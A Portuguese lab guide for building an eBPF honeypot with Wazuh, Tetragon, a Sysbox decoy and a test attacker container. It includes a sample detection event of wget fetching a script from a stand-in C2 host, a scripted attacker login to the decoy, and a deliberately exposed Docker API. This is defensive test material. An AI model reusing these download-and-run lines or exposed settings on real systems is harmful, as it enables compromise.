C=/etc/wazuh-indexer/certs; sudo curl -s --cacert $C/root-ca.pem --cert $C/admin.pem --key $C/admin-key.pem https://127.0.0.1:9200/_cluster/health | grep -o '"status":"[a-z]*"'
dpkg -l wazuh-manager wazuh-indexer wazuh-dashboard | awk '/^[hi]i/{print $1,$2,$3}'
```

**Deve aparecer:** quatro `active`; `talk to server... OK`; `"status":"green"` (ou `yellow`, aceitável); e três linhas `hi … 4.14.10-1` (o `h` indica o pacote travado).
- `inactive` ou `failed` no indexer: espere mais 2 minutos e repita; se continuar, veja o P2.

**No navegador:** o endereço do painel. **[WIN]** a linha de carga mostra `painel=…`: `https://IP_102` (Proxmox) ou `https://127.0.0.1:8443` (VirtualBox). Aceite o aviso do certificado. Usuário `admin` e a senha do cofre. Deve abrir o painel do Wazuh.

**Snapshot:**
> **No Proxmox:** [PVE] `qm snapshot 102 fase2-wazuh`
> **No VirtualBox:** [WIN] `& $VBM snapshot wazuh take fase2-wazuh`

---

## Fase 3. VM 101: Ubuntu, kernel, Docker e Sysbox (60 min)

**O quê e por quê:** a VM 101 é o "servidor" do honeypot (camada L1). Ela roda o sensor (Tetragon) e a isca (L2). Aqui você instala o sistema e as ferramentas de base, todas em **versões fixas**, as mesmas do lab validado.

### 3.1 Criar a VM

#### No Proxmox

```bash
# [PVE]
. /root/kit/lab.env
qm status 101 >/dev/null 2>&1 && echo "A VM 101 JA EXISTE" || {
qm create 101 --name EBPF --sockets 2 --cores 1 --memory 2560 --cpu x86-64-v2-AES --ostype l26 \
  --scsihw virtio-scsi-single --scsi0 $STORAGE:32,format=qcow2,iothread=1 \
  --ide2 $STORAGE:iso/ubuntu-26.04-live-server-amd64.iso,media=cdrom --boot 'order=scsi0;ide2' \
  --net0 virtio,bridge=vmbr0 --agent 0 --onboot 1
qm start 101; }
```

Abra o console: interface do Proxmox → **101 (EBPF)** → **Console**.

#### No VirtualBox

Como no 2.1, com estes valores:

| Campo | Valor |
|---|---|
| Nome | `EBPF` |
| Imagem ISO | `Downloads\ubuntu-26.04-live-server-amd64.iso` |
| Tipo / Versão | `Linux` / `Ubuntu (64-bit)` |
| Pular a instalação desassistida | **marcado** |
| Memória base | `3072` MB |
| Processadores | `2` |
| EFI | desmarcado |
| Disco rígido virtual | **32 GB**, sem pré-alocar |

Depois: **Configurações → Rede → Adaptador 1**: **Rede NAT**, **HoneypotNAT**. **Iniciar**.

### 3.2 Instalar o Ubuntu 26.04

Siga o [Anexo: o instalador do Ubuntu, tela a tela](#anexo-o-instalador-do-ubuntu-tela-a-tela), coluna **VM 101**.

**Deve aparecer** no console, depois do reboot: `EBPF login:`.

### 3.3 Chave SSH e cópia dos arquivos

```powershell
# [WIN] no PowerShell do Windows: o prompt comeca com "PS C:\". (pede a senha do ADMIN_L1 uma ou duas vezes)
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
$k = (Get-Content "$HOME\.ssh\id_ed25519.pub").Trim()
ssh -p $P101 "$ADMIN_L1@$H101" "mkdir -p ~/.ssh && chmod 700 ~/.ssh && (grep -qxF '$k' ~/.ssh/authorized_keys 2>/dev/null || echo '$k' >> ~/.ssh/authorized_keys) && chmod 600 ~/.ssh/authorized_keys"
ssh -o BatchMode=yes -p $P101 "$ADMIN_L1@$H101" 'hostname; uname -r'
scp -P $P101 -r "$PASTA\kit\vm101" "$PASTA\kit\exemplos-politicas" "$PASTA\kit\lab.env" "$PASTA\scripts" "${ADMIN_L1}@${H101}:"
ssh -p $P101 "$ADMIN_L1@$H101" "ls -d vm101 exemplos-politicas scripts lab.env; ls vm101/sbin/hp-politicas-hash"
```

**Deve aparecer:** `EBPF` e um kernel `7.0.0-…` **sem pedir senha** na 2ª linha `ssh`; depois, a cópia e os nomes `vm101`, `exemplos-politicas`, `scripts`, `lab.env` e `vm101/sbin/hp-politicas-hash`. **Se a VM já recebeu uma cópia de outra versão da pasta,** antes do `scp` renomeie as pastas antigas: [101] `cd ~ && for d in vm101 scripts; do [ -d $d ] && mv $d $d-antigo-$(date +%H%M); done`.

### 3.4 Pacotes com versão fixa

**O quê e por quê:**
- o **kernel 7.0.0-42**, em que o Tetragon e o Sysbox foram validados;
- o **Docker 29.9.2**;
- o **agente do Wazuh 4.14.10**;
- o **Sysbox 0.7.1**, que faz um contêiner parecer uma máquina inteira: é a isca.

Tudo é travado com `apt-mark hold`, para não ser atualizado sozinho.

```powershell
# [WIN] entra na VM 101
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
ssh -p $P101 "$ADMIN_L1@$H101"
```

```bash
# [101] (no terminal da VM 101)
sudo -i
```

O `sudo -i` pede a senha do `ADMIN_L1`. O prompt passa a terminar em `#`. **Os blocos [101] desta e das próximas fases rodam neste terminal de root.**

```bash
# [101] (root)
sed -i 's/\r$//' /home/$SUDO_USER/lab.env
install -d -m 755 /etc/hp && install -m 644 /home/$SUDO_USER/lab.env /etc/hp/lab.env && . /etc/hp/lab.env && echo "manager=$IP_102"
[ "$ADMIN_L1" = "$SUDO_USER" ] && echo ADMIN_OK || echo "PARE: o lab.env diz ADMIN_L1=$ADMIN_L1, mas voce entrou como $SUDO_USER. Veja docs/PROBLEMAS.md, P21"
getent hosts download.docker.com >/dev/null && echo DNS_OK || echo "SEM DNS: pare aqui e veja docs/PROBLEMAS.md, P17"
systemctl stop apt-daily.timer apt-daily-upgrade.timer unattended-upgrades 2>/dev/null
sed -i -E "s#http://(archive|security)\.ubuntu\.com/ubuntu/?#$MIRROR/#" /etc/apt/sources.list.d/ubuntu.sources
install -m 0755 -d /etc/apt/keyrings
curl -fsSL https://download.docker.com/linux/ubuntu/gpg -o /etc/apt/keyrings/docker.asc && chmod a+r /etc/apt/keyrings/docker.asc
gpg --show-keys /etc/apt/keyrings/docker.asc | grep -q 9DC858229FC7DD38854AE2D88D81803C0EBFCD88 && echo CHAVE_DOCKER_OK
printf 'Types: deb\nURIs: https://download.docker.com/linux/ubuntu\nSuites: resolute\nComponents: stable\nArchitectures: amd64\nSigned-By: /etc/apt/keyrings/docker.asc\n' > /etc/apt/sources.list.d/docker.sources
curl -fsSL https://packages.wazuh.com/key/GPG-KEY-WAZUH | gpg --batch --yes --no-default-keyring --keyring gnupg-ring:/usr/share/keyrings/wazuh.gpg --import && chmod 644 /usr/share/keyrings/wazuh.gpg
echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] https://packages.wazuh.com/4.x/apt/ stable main" > /etc/apt/sources.list.d/wazuh.list
apt-get update -q | tail -2
```

**Deve aparecer:** `manager=<IP da VM 102>`, `ADMIN_OK`, `DNS_OK`, `CHAVE_DOCKER_OK` e `Reading package lists... Done` sem `Err:`. **Se aparecer `Err:` no espelho**, veja o P4.

```bash
# [101] (root) instalacao (~5 min)
export DEBIAN_FRONTEND=noninteractive; V=5:29.9.2-1~ubuntu.26.04~resolute
apt-get install -y -q linux-image-7.0.0-42-generic=7.0.0-42.42 linux-modules-7.0.0-42-generic=7.0.0-42.42 \
  docker-ce=$V docker-ce-cli=$V docker-ce-rootless-extras=$V containerd.io=2.4.2-3~ubuntu.26.04~resolute \
  docker-buildx-plugin=0.38.1-1~ubuntu.26.04~resolute docker-compose-plugin=5.6.1-1~ubuntu.26.04~resolute logrotate jq | tail -3
WAZUH_MANAGER=$IP_102 WAZUH_AGENT_NAME=honeypot apt-get install -y -q wazuh-agent=4.14.10-1 | tail -2
systemctl disable --now wazuh-agent
cd /tmp && [ -f sysbox-ce_0.7.1.linux_amd64.deb ] || curl -fLO https://github.com/nestybox/sysbox/releases/download/v0.7.1/sysbox-ce_0.7.1.linux_amd64.deb
echo "9d6d5484f980d0a17f86c492c1262015c2afb66280bdb97215b79fde6a0261c5  sysbox-ce_0.7.1.linux_amd64.deb" | sha256sum -c && apt-get install -y -q /tmp/sysbox-ce_0.7.1.linux_amd64.deb | tail -2
apt-mark hold linux-generic linux-image-generic linux-headers-generic docker-ce docker-ce-cli containerd.io wazuh-agent
systemctl start apt-daily.timer apt-daily-upgrade.timer
```

**Deve aparecer:** nenhuma linha `E:`, `sysbox-ce_0.7.1.linux_amd64.deb: OK` e as mensagens `… set on hold.`. O agente do Wazuh fica desligado até a Fase 5, de propósito.

### 3.5 Configuração de base e imagens

**O quê e por quê:**
- **kernel 42 no boot:** o GRUB passa a iniciar sempre o 7.0.0-42;
- **exceção do AppArmor:** sem ela, o Sysbox não consegue montar o sistema de arquivos dele;
- **needrestart:** não reinicia o Docker sozinho, o que derrubaria a isca;
- **grupos:** o administrador fica fora dos grupos `docker` e `lxd`, que dariam root sem senha;
- **imagens:** baixa as imagens dos contêineres **pelo digest**, a impressão digital exata de cada uma.

```bash
# [101] (root)
. /etc/hp/lab.env && cd /home/$ADMIN_L1/vm101
diff <(jq -S . /etc/docker/daemon.json) <(jq -S . etc/daemon.json) && echo DAEMON_JSON_IGUAL || { install -m 644 etc/daemon.json /etc/docker/daemon.json; systemctl restart docker; echo DAEMON_JSON_INSTALADO; }
sed -i 's/^GRUB_DEFAULT=.*/GRUB_DEFAULT="Advanced options for Ubuntu>Ubuntu, with Linux 7.0.0-42-generic"/' /etc/default/grub && update-grub 2>&1 | tail -1
grep -c "Ubuntu, with Linux 7.0.0-42-generic'" /boot/grub/grub.cfg
install -m 644 etc/fusermount3 /etc/apparmor.d/local/fusermount3 && apparmor_parser -r /etc/apparmor.d/fusermount3
install -m 644 etc/hp-lab.conf /etc/needrestart/conf.d/hp-lab.conf && perl -c /etc/needrestart/conf.d/hp-lab.conf
systemctl disable --now lxd-installer.socket 2>/dev/null; gpasswd -d $ADMIN_L1 lxd 2>/dev/null; gpasswd -d $ADMIN_L1 docker 2>/dev/null; true
p(){ docker pull -q "$1@$2" >/dev/null && docker tag "$1@$2" "$1:$3" && echo "ok $1:$3"; }
p quay.io/cilium/tetragon sha256:deda51c3f88e4d26b4d76c99ea207f2b05f9e40c210e0f04a37ca632ab7bf527 v1.7.0
p nestybox/ubuntu-jammy-systemd-docker sha256:332b4b7b89d3c308e0f9ceb4a9886b210b1dcb1665bdaa52ef30c486d4e4139e latest
p alpine  sha256:f59abe656b692d901e184be3445e084786602108599d2a51d229c0f5a48c71bf latest
p busybox sha256:a46257e06c82ad85242d0d38077d0a52d9896389ca60a1a59d3463db586e5fa4 latest
p ubuntu  sha256:065aa8626841f16057b78b027b464cd59c4fac36c204c72dcbf48d66f5fa8a96 latest
p ubuntu  sha256:74b12b11ffa550fba1929ad4d8d16533c34f6612728469671afba1b03b66881c 22.04
p debian  sha256:9c6e381421d0f48d1b8133e573f33c185ee16cbf505eda9c4a8a4791b25ea8a6 latest
p docker  sha256:2357639ad1ea7d0194134bf3292622fd4e562483966ed674e5d7c945b5f3b28d cli
```

**Deve aparecer:** `DAEMON_JSON_IGUAL` (ou `…INSTALADO`); um número **maior que 0** no `grep -c`; `Syntax OK`; oito linhas `ok …`. **Se alguma imagem falhar,** veja o P6. **Se o `grep -c` der `0`,** veja o P5.

```bash
# [101] (root) ATENCAO: reinicia a VM; a conexao cai e voce volta ao PowerShell
reboot
```

### 3.6 Aceite da Fase 3

Espere 1 minuto e entre de novo (o bloco [WIN] do 3.4 e `sudo -i`):

```bash
# [101] (root)
uname -r
apt-mark showhold | tr '\n' ' '; echo
docker version --format '{{.Server.Version}}'; sysbox-runc --version | grep version
docker run --rm --runtime=sysbox-runc alpine cat /proc/self/uid_map
docker images --digests | wc -l
. /etc/hp/lab.env; id $ADMIN_L1
```

**Deve aparecer:**
- `7.0.0-42-generic`;
- os 7 pacotes em hold;
- `29.9.2` e `version: 0.7.1`;
- `0     165536      65536`: o root do contêiner não é o root da VM;
- `9`;
- o `id` sem `docker` e sem `lxd`.

**Snapshot:**
> **No Proxmox:** [PVE] `qm snapshot 101 fase3-base`
> **No VirtualBox:** [WIN] `& $VBM snapshot EBPF take fase3-base`

---

## Fase 4. Tetragon e isca (15 min)

**O quê e por quê:**
- **Tetragon:** o sensor eBPF, que observa os processos dentro do kernel. Ele é instalado **sem nenhuma política**: já registra toda execução e todo fim de processo. As políticas (arquivos `.yaml`) são escritas por você depois; os modelos estão em [`kit/exemplos-politicas/`](kit/exemplos-politicas/README.md).
- **Pastas de políticas carregadas ao vivo:** `/usr/local/lib/hp/contencao` (escalada) e `/usr/local/lib/hp/corte` (corte de sessão). Começam **vazias**.
- **Isca (*host-falso*):** criada pelo `hp-rebuild-l2`.

```bash
# [101] (root)
. /etc/hp/lab.env && cd /home/$ADMIN_L1/vm101
mkdir -p /etc/tetragon/tetragon.conf.d /etc/tetragon/tetragon.tp.d /var/log/tetragon /var/run/tetragon
install -m 644 tetragon/conf.d/* /etc/tetragon/tetragon.conf.d/
ls /etc/tetragon/tetragon.tp.d | wc -l
mountpoint -q /sys/fs/bpf || mount -t bpf bpf /sys/fs/bpf
docker inspect tetragon >/dev/null 2>&1 || docker run -d --name tetragon --restart unless-stopped --hostname "$(hostname)" --pid=host --cgroupns=host --privileged \
  -v /etc/tetragon:/etc/tetragon -v /sys/kernel:/sys/kernel -v /sys/fs/bpf:/sys/fs/bpf \
  -v /var/log/tetragon:/var/log/tetragon -v /var/run/tetragon:/var/run/tetragon quay.io/cilium/tetragon:v1.7.0
for i in $(seq 1 60); do docker logs tetragon 2>&1 | grep -q "Listening for events" && break; sleep 2; done
docker exec tetragon tetra --server-address unix:///var/run/tetragon/tetragon.sock tracingpolicy list | awk 'NR>1' | wc -l
sleep 5; ls -l /var/log/tetragon/tetragon.log
```

**Deve aparecer:** `0` (pasta de políticas vazia), `0` (nenhuma política carregada) e o `tetragon.log` com tamanho maior que 0 (os eventos de execução já estão sendo gravados).

```bash
# [101] (root) opcoes do Tetragon que acrescentam campos aos eventos (so para consulta; docs/CAMPOS.md)
docker run --rm --entrypoint tetragon quay.io/cilium/tetragon:v1.7.0 --help 2>&1 | grep -E '^\s+--(enable-|field-filters|redaction-filters|export-(allow|deny)list)' | cut -c1-110
```

**Deve aparecer:** uma lista de opções `--enable-…`, `--field-filters`, `--export-allowlist`… Compare com a tabela do `docs/CAMPOS.md`. **[a confirmar]** a lista exata da v1.7.0.

```bash
# [101] (root) scripts, servicos e a isca
. /etc/hp/lab.env && cd /home/$ADMIN_L1/vm101
install -m 755 sbin/hp-export-l2 sbin/hp-isca-ssh sbin/hp-l2-donos sbin/hp-l2-log sbin/hp-periodo sbin/hp-politicas-hash sbin/hp-rebuild-l2 sbin/hp-tetragon-log sbin/hp-verifica-l1 /usr/local/sbin/
install -m 750 sbin/hp-corte-sessao /usr/local/sbin/
install -d -m 755 /usr/local/lib/hp/contencao /usr/local/lib/hp/corte /usr/local/lib/hp/debs /var/log/hp /var/lib/hp-evidencias
install -m 755 lib-hp/01-host-falso.sh /usr/local/lib/hp/ && install -m 644 lib-hp/debs/wget-l2.deb /usr/local/lib/hp/debs/
hp-politicas-hash
install -m 600 etc/isca-ssh.conf /etc/hp/isca-ssh.conf
install -m 644 systemd/hp-l2-api-log.service systemd/hp-l2-ssh-log.service systemd/hp-l2-donos.service systemd/hp-tetragon-log.service systemd/hp-corte-sessao.service /etc/systemd/system/
install -m 644 logrotate/* /etc/logrotate.d/
systemctl daemon-reload && systemctl enable hp-l2-donos hp-l2-api-log hp-l2-ssh-log && systemctl enable --now hp-tetragon-log
systemd-run --unit=hp-rebuild-l2 --collect /usr/local/sbin/hp-rebuild-l2
sleep 5; journalctl -u hp-rebuild-l2 -o cat -f
```

- **Deve aparecer:** `/usr/local/lib/hp/contencao: vazia`, `/usr/local/lib/hp/corte: vazia` e o andamento do `hp-rebuild-l2`.
- Em 2 a 3 minutos, ele termina com `_ping: OK`, `imagens em L2: 6`, `ssh 2222: SSH-2.0-OpenSSH_8.9p1`, `wget em L2: /usr/bin/wget` e `fim: N s`. Tecle **Ctrl+C** para sair do acompanhamento.
- Na primeira vez, as linhas `host-falso ausente` e `AVISO: export falhou` são normais: ainda não há isca para exportar. No lab de teste, o `hp-rebuild-l2` levou 57 s.
- **Se aparecer `edite /etc/hp/lab.env`,** o arquivo ainda tem `EDITE_AQUI`.

### Aceite da Fase 4

```bash
# [101] (root)
. /etc/hp/lab.env
curl -s -m 5 "http://$IP_101:2375/_ping"; echo
docker exec host-falso timeout 5 curl -s -m4 -o /dev/null http://1.1.1.1 && echo L2_COM_SAIDA || echo L2_SEM_SAIDA
docker -H tcp://$IP_101:2375 run --rm alpine wget -T5 -q -O- http://1.1.1.1 >/dev/null 2>&1 && echo L3_COM_SAIDA || echo L3_SEM_SAIDA
/usr/local/sbin/hp-l2-log --conferir && /usr/local/sbin/hp-l2-donos --conferir && echo L2_OK
```

**Deve aparecer:** `OK` (a API da isca responde), `L2_COM_SAIDA`, `L3_COM_SAIDA` e `L2_OK`.

**A isca tem saída para a internet** (e para a rede onde o lab está): esta versão não tem regra de firewall para ela. É de propósito, para o atacante agir como num servidor real; o preço está no [`docs/ARQUITETURA.md`](docs/ARQUITETURA.md), "Limites". O endereço `c2.evil` dos testes aponta para `192.0.2.1`, que não existe: o download de teste nunca baixa nada.

**Snapshot:**
> **No Proxmox:** [PVE] `qm snapshot 101 fase4-isca`
> **No VirtualBox:** [WIN] `& $VBM snapshot EBPF take fase4-isca`

> **Nunca reinicie `docker`, `containerd` ou `sysbox` na VM 101 sem recriar a isca logo depois** (`hp-rebuild-l2`): a isca quebra (P10).

---

## Fase 5. Regras do Wazuh e agente (15 min)

**O quê e por quê:**
- **Regras e decoders:** ensinam o Wazuh a ler os eventos do Tetragon e da isca e a reconhecer ataques. A lista de regras ativas e do que cada uma depende está no [`docs/REGRAS.md`](docs/REGRAS.md).
- **Agente:** o programa da VM 101 que envia esses eventos ao Wazuh.

```bash
# [102]  (ssh -p $P102 "$ADMIN_102@$H102")
cd ~/vm102
sudo install -o wazuh -g wazuh -m 660 rules/tetragon_*.xml rules/dockerd_l2_rules.xml rules/isca_ssh_rules.xml /var/ossec/etc/rules/
[ -f /var/ossec/etc/rules/zz_regras_personalizadas.xml ] || sudo install -o wazuh -g wazuh -m 660 rules/zz_regras_personalizadas.xml /var/ossec/etc/rules/
sudo install -o wazuh -g wazuh -m 660 decoders/*.xml /var/ossec/etc/decoders/
sudo install -o root -g wazuh -m 750 integrations/custom-webhook integrations/custom-webhook.py /var/ossec/integrations/
sudo install -m 755 sbin/hp-webhook-receptor sbin/hp-canal-webhook /usr/local/sbin/
sudo install -m 644 systemd/hp-webhook-receptor.service /etc/systemd/system/
sudo cp -n /var/ossec/etc/ossec.conf /root/ossec.conf.instalador
sudo install -o root -g wazuh -m 660 ossec.conf /var/ossec/etc/ossec.conf
sudo install -o root -g wazuh -m 640 local_internal_options.conf /var/ossec/etc/local_internal_options.conf
sudo /var/ossec/bin/wazuh-analysisd -t && echo REGRAS_OK && sudo systemctl restart wazuh-manager
sudo systemctl daemon-reload && sudo systemctl enable hp-webhook-receptor && sudo systemctl restart hp-webhook-receptor && systemctl is-active hp-webhook-receptor
```

- **Deve aparecer:** `REGRAS_OK` e `active`.
- **Se aparecer `ERROR` no `wazuh-analysisd -t`,** a mensagem diz o arquivo e a linha. Não reinicie o manager antes de corrigir. **[a confirmar]** nesta versão.
- O `zz_regras_personalizadas.xml` só é instalado se ainda não existir: ele é **seu**, para as suas regras.

Sobre o registro do agente: ele se registra **sem senha**. A consequência é que qualquer máquina da mesma rede poderia registrar um agente no Wazuh.

```bash
# [101] (root)
. /etc/hp/lab.env && cd /home/$ADMIN_L1/vm101
cp -n /var/ossec/etc/ossec.conf /root/ossec.conf.pacote
sed "s/@IP_102@/$IP_102/" ossec/ossec.conf > /tmp/ossec.conf && grep -q "<address>$IP_102</address>" /tmp/ossec.conf && echo ENDERECO_OK
install -o root -g wazuh -m 660 /tmp/ossec.conf /var/ossec/etc/ossec.conf && rm -f /tmp/ossec.conf
install -o root -g wazuh -m 640 ossec/local_internal_options.conf /var/ossec/etc/local_internal_options.conf
install -o root -g wazuh -m 750 ar-bin/hp-escalada-contencao.sh /var/ossec/active-response/bin/
systemctl enable --now wazuh-agent; sleep 20
grep -E "Connected to the server|ERROR" /var/ossec/logs/ossec.log | tail -3
```

**Deve aparecer:** `ENDERECO_OK` e `Connected to the server ([IP da VM 102]:1514/tcp)`.

### Aceite da Fase 5

```bash
# [102]
sudo /var/ossec/bin/agent_control -l | grep honeypot
EV='Dec  2 12:00:00 EBPF tetragon-events: {"process_exec":{"process":{"binary":"/usr/bin/wget","arguments":"-qO- http://c2.evil/bot.sh","uid":165536,"ns":{"user":{"inum":4026532397}}},"parent":{"binary":"/bin/sh"}},"node_name":"EBPF","time":"2026-12-02T12:00:00.000000000Z"}'
echo "$EV" | sudo /var/ossec/bin/wazuh-logtest 2>&1 | grep -A3 'Phase 3' | grep -E "id:|level:"
sudo tail -n 200 /var/ossec/logs/alerts/alerts.json | grep -c '"id":"110000"'
```

**Deve aparecer:**
- `ID: 001, Name: honeypot, IP: any, Active`;
- `id: '110010'` e `level: '5'`: o evento de exemplo (um `wget` dentro da isca) passou pelas regras certas (`docs/REGRAS.md`, "Testar uma regra");
- um número maior que 0: os eventos do Tetragon já chegam como alerta 110000.

**Snapshot:**
> **No Proxmox:** [PVE] `qm snapshot 101 fase5-agente && qm snapshot 102 fase5-regras`
> **No VirtualBox:** [WIN] `& $VBM snapshot EBPF take fase5-agente; & $VBM snapshot wazuh take fase5-regras`

---

## Fase 6. O atacante (15 a 35 min)

**O quê e por quê:** uma máquina pequena de onde partem os ataques de teste contra a isca. Nela fica o `atacante.py`, com dois perfis: **A** (reconhecimento e persistência) e **B** (download-e-execução). Detalhes em [`docs/TESTES.md`](docs/TESTES.md).

### 6.1 Criar e preparar

#### No Proxmox

Um contêiner leve do Proxmox (**CT 103**), com Debian 12:

```bash
# [PVE]
. /root/kit/lab.env
[ -f /root/kit/atacante/atacante.py ] && echo KIT_V2 || echo "KIT ANTIGO NO PROXMOX: refaca o bloco [WIN] do 1.4 e rode este bloco de novo"
pct status 103 >/dev/null 2>&1 && echo "O CT 103 JA EXISTE" || \
pct create 103 $STORAGE:vztmpl/debian-12-standard_12.12-1_amd64.tar.zst --hostname atacante --memory 384 --swap 0 --cores 1 \
  --rootfs $STORAGE:4 --unprivileged 1 --net0 name=eth0,bridge=vmbr0,ip=$IP_103/$MASK,gw=$GW --nameserver $DNS
pct start 103 2>/dev/null; sleep 5
pct exec 103 -- sh -c 'export DEBIAN_FRONTEND=noninteractive; apt-get update -q >/dev/null && apt-get install -y -q curl python3-paramiko openssh-client | tail -1'
pct push 103 /root/kit/lab.env /root/lab.env
for f in /root/kit/atacante/*; do pct push 103 "$f" "/root/$(basename "$f")"; done
pct exec 103 -- ls /root
```

**Deve aparecer:** `KIT_V2` e a lista `atacante-a-comandos.txt atacante.py lab.env` (se o CT 103 já existia, podem aparecer também arquivos antigos; não atrapalham).

#### No VirtualBox

1. Crie a VM como no 2.1, com: Nome `atacante`; ISO `ubuntu-24.04.x-live-server-amd64.iso`; **Memória `2048` MB** (o instalador precisa; no item 4 ela desce para 1 GB); Processadores `1`; disco **10 GB**. Rede: **Rede NAT**, **HoneypotNAT**.
2. Instale o Ubuntu pelo [Anexo](#anexo-o-instalador-do-ubuntu-tela-a-tela), coluna **atacante**.
3. Copie a chave e os arquivos, e instale o paramiko:
   ```powershell
   # [WIN] (pede a senha do ADMIN_103 uma ou duas vezes)
   $PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
   $k = (Get-Content "$HOME\.ssh\id_ed25519.pub").Trim()
   ssh -p $P103 "$ADMIN_103@$H103" "mkdir -p ~/.ssh && chmod 700 ~/.ssh && (grep -qxF '$k' ~/.ssh/authorized_keys 2>/dev/null || echo '$k' >> ~/.ssh/authorized_keys) && chmod 600 ~/.ssh/authorized_keys"
   scp -P $P103 "$PASTA\kit\atacante\atacante.py" "$PASTA\kit\atacante\atacante-a-comandos.txt" "$PASTA\kit\lab.env" "${ADMIN_103}@${H103}:"
   ssh -t -p $P103 "$ADMIN_103@$H103" "sed -i 's/\r$//' ~/lab.env; sudo apt-get install -y -q python3-paramiko curl | tail -1; ls ~"
   ```
   **Deve aparecer** no fim: `atacante-a-comandos.txt atacante.py lab.env`.
4. Desligue a VM (`ssh -p $P103 "$ADMIN_103@$H103" sudo poweroff`), mude a memória para **1024 MB** (Configurações → Sistema) e ligue de novo. **[a confirmar]** se o Ubuntu 24.04 instala com menos de 2 GB.

### 6.2 Aceite da Fase 6: o primeiro ataque

Entre no atacante:
> **No Proxmox:** [PVE] `pct start 103 2>/dev/null; pct enter 103`
> **No VirtualBox:** [WIN] (linha de carga e) `ssh -p $P103 "$ADMIN_103@$H103"`

```bash
# [ATK]
python3 ~/atacante.py --perfil A
```

**Deve aparecer:** `alvo <IP_101>:2222, perfil A (usuario admin)…`, uma linha por comando, quase todas com `rc=0`, e `fim`. A linha `0` é o marcador `/bin/echo hp-ataque=A-<id>`. Digite `exit` para sair do atacante.

**No painel** (`$PAINEL`), em **Threat Hunting** → **Events** (ou **Discover**), filtre `rule.id:110040` (login na isca) e depois `rule.id:110300` (o marcador do atacante). **[a confirmar]** os nomes dos menus do painel 4.14.

**Snapshot** (com o atacante desligado):
> **No Proxmox:** [PVE] `pct stop 103; pct snapshot 103 fase6-atacante`
> **No VirtualBox:** [WIN] `& $VBM snapshot atacante take fase6-atacante`

---

## Fase 7. Resposta: escalada, webhook e corte (40 min)

**O quê e por quê:**
- **Escalada:** quando o Wazuh vê uma **cadeia** de ataque, manda o agente carregar no Tetragon **todas** as políticas de `/usr/local/lib/hp/contencao`.
- **Webhook:** envia os alertas graves a um "receptor" de teste, por dois caminhos: a integração do manager e o canal do painel (Notifications).
- **Corte:** mata a sessão SSH de quem tenta baixar algo (`wget`/`curl`) dentro da isca, usando a política de `/usr/local/lib/hp/corte`.

As duas pastas estão vazias. Nesta fase você testa cada mecanismo **vazio** (ele avisa e não faz nada) e **com o exemplo** do kit (ele age), e depois **tira o exemplo**: o lab termina sem políticas, pronto para as suas.

### 7.1 Escalada

Um robô que entra por SSH e já roda `docker` é uma cadeia (regra 110042). Entre no atacante (rótulo [ATK], na tabela do começo do guia) e rode:

```bash
# [ATK] (digite a senha da isca: admin)
. ~/lab.env; ssh -p 2222 -o StrictHostKeyChecking=no admin@$IP_101 docker ps
```

```bash
# [101] (root), ~30 s depois
tail -1 /var/log/hp/active-response.log
```

**Deve aparecer:** `hp-escalada: AVISO: nenhuma politica em /usr/local/lib/hp/contencao; nada carregado (regra 110042)` (ou 110041). A escalada funcionou; só não havia nada para carregar.

Agora com o exemplo de contenção:

```bash
# [101] (root)
. /etc/hp/lab.env; install -m 644 /home/$ADMIN_L1/exemplos-politicas/contencao/*.yaml /usr/local/lib/hp/contencao/
hp-politicas-hash
```

Espere **10 minutos** desde o último ataque (o Wazuh precisa "esquecer" a cadeia anterior; P11) e repita o `ssh … docker ps` no atacante. Desta vez, o `docker ps` pode responder normalmente: a contenção vale **a partir** da cadeia.

```bash
# [101] (root), ~30 s depois
tail -1 /var/log/hp/active-response.log
hp-periodo status
```

**Deve aparecer:** no `hp-politicas-hash`, `/usr/local/lib/hp/contencao: SHA256SUMS com 4 politica(s)`; depois do ataque, `contencao carregada pela escalada (regra 110042): …` (ou 110041) com 4 nomes, e as 4 políticas no `status`, cada uma com `enforce`. **No painel:** 110042 ou 110041 (cadeia), 110033 (a AR rodou) e quatro 110032 (políticas carregadas).

Devolva o lab ao repouso e tire o exemplo:

```bash
# [101] (root)
hp-periodo monitoramento
rm -f /usr/local/lib/hp/contencao/*.yaml && hp-politicas-hash
```

**Deve aparecer:** só `/usr/local/lib/hp/contencao: vazia` e `/usr/local/lib/hp/corte: vazia`. O `hp-periodo` não escreve nada: lista vazia = nenhuma política carregada.

### 7.2 Webhook

**Caminho 1, integração do manager:** o manager envia todo alerta de **nível 12 ou mais**. No 7.1, as quatro 110032 (nível 12, "contenção carregada") já foram enviadas. A 110041 (nível 7) não vai.

```bash
# [102]
sudo grep '"caminho": "/wazuh"' /var/log/hp-webhook/recebidos.jsonl | tail -n 3 | cut -c1-200
```

**Deve aparecer:** linhas com `"caminho": "/wazuh"` e um alerta (`"alerta": {…`). **[a confirmar]** que as 110032 do 7.1 chegam aqui.

**Se não aparecer nenhuma linha,** gere um alerta de nível 12 na hora: uma linha `ERRO:` no registro da escalada vira a regra 110035 ("escalada falhou").

```bash
# [101] (root) linha de teste, marcada como teste
echo "$(LC_ALL=C date '+%b %e %H:%M:%S') $(hostname) hp-escalada: ERRO: teste do webhook (guia 7.2), nao e falha real" >> /var/log/hp/active-response.log
```

Espere 30 s e repita o bloco [102] acima. Deve aparecer uma linha nova com `"caminho": "/wazuh"`, `"de": "127.0.0.1"` e `"level": 12` ("Escalada automatica FALHOU"), cerca de 1 s depois da linha de teste (conferido no Proxmox). **Se aparecer `Permission denied`,** faltou o `sudo -i` na VM 101.

**Caminho 2, canal do painel (Notifications):**

```bash
# [102]
sudo hp-canal-webhook criar
sudo hp-canal-webhook testar
sleep 3; sudo tail -n 1 /var/log/hp-webhook/recebidos.jsonl | cut -c1-200
```

**Deve aparecer:** `{"config_id":"hp-webhook"}` no `criar`, um resultado com `"delivery_status":{"status_code":"200","status_text":"{\"ok\":true}"}` no `testar` e, no receptor, uma linha com `"caminho": "/notifications"`, `"de": "127.0.0.1"` e `"texto": "Test message content body…"` (conferido no Proxmox: o `127.0.0.1` funciona).

